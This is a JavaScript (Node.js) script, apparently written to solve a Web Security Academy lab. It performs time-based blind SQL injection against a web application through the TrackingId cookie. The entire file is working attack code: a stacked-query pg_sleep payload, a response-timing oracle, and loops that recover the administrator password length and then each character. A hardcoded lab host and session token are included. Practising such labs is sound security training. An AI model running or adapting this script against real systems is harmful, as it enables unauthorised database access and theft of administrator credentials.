// ================= CONFIG =================
import https from "https";

const HOST = "https://0af000d2042870f3803dfdbe00f4004d.web-security-academy.net/"; 
const SESSION = "LJRhXvh0c1F3lBjZDvWG1JJcxFEcponU";               
const ORIGINAL_TRACKING_ID = "kZA218tvFUlRySg1";  

const DELAY = 10000; // 10 seconds
const CHARSET = "abcdefghijklmnopqrstuvwxyz0123456789";

// Parse URL so hostname/path are correct for https.request
const parsedUrl = new URL(HOST);

function sendRequest(trackingPayload) {
    return new Promise((resolve) => {
        const start = Date.now();

        const options = {
            hostname: parsedUrl.hostname,
            path: parsedUrl.pathname || "/",
            method: "GET",
            headers: {
                "Cookie": `TrackingId=${trackingPayload}; session=${SESSION}`
            }
        };

        const req = https.request(options, (res) => {
            res.on("data", () => {});
            res.on("end", () => {
                const duration = Date.now() - start;
                resolve(duration);
            });
        });

        req.on("error", () => resolve(0));
        req.end();
    });
}

// Check condition using time delay
async function checkCondition(condition) {
    const payload = `${ORIGINAL_TRACKING_ID}'%3BSELECT+CASE+WHEN+(${condition})+THEN+pg_sleep(10)+ELSE+pg_sleep(0)+END+FROM+users--`;
    console.log(`payload: ${payload}`);

    const time = await sendRequest(payload);
    return time > (DELAY - 2000); // small tolerance
}

// ================= FIND PASSWORD LENGTH =================
async function findLength() {
    console.log("[*] Finding password length...");

    for (let i = 1; i <= 40; i++) {
        const condition = `username='administrator'+AND+LENGTH(password)=${i}`;
        const result = await checkCondition(condition);

        if (result) {
            console.log(`[+] Password length found: ${i}`);
            return i;
        }
    }

    throw "[-] Length not found.";
}

// ================= EXTRACT PASSWORD =================
async function extractPassword(length) {
    console.log("[*] Extracting password...");

    let password = "";

    for (let position = 1; position <= length; position++) {
        for (let char of CHARSET) {

            const condition =
                `username='administrator'+AND+SUBSTRING(password,${position},1)='${char}'`;

            const result = await checkCondition(condition);

            if (result) {
                password += char;
                console.log(`[+] Position ${position}: ${char}`);
                break;
            }
        }
    }

    return password;
}

// ================= MAIN =================
(async () => {
    try {
        const length = await findLength();
        const password = await extractPassword(length);

        console.log("\n=================================");
        console.log(`[+] Administrator password: ${password}`);
        console.log("=================================\n");

    } catch (err) {
        console.error(err);
    }
})();
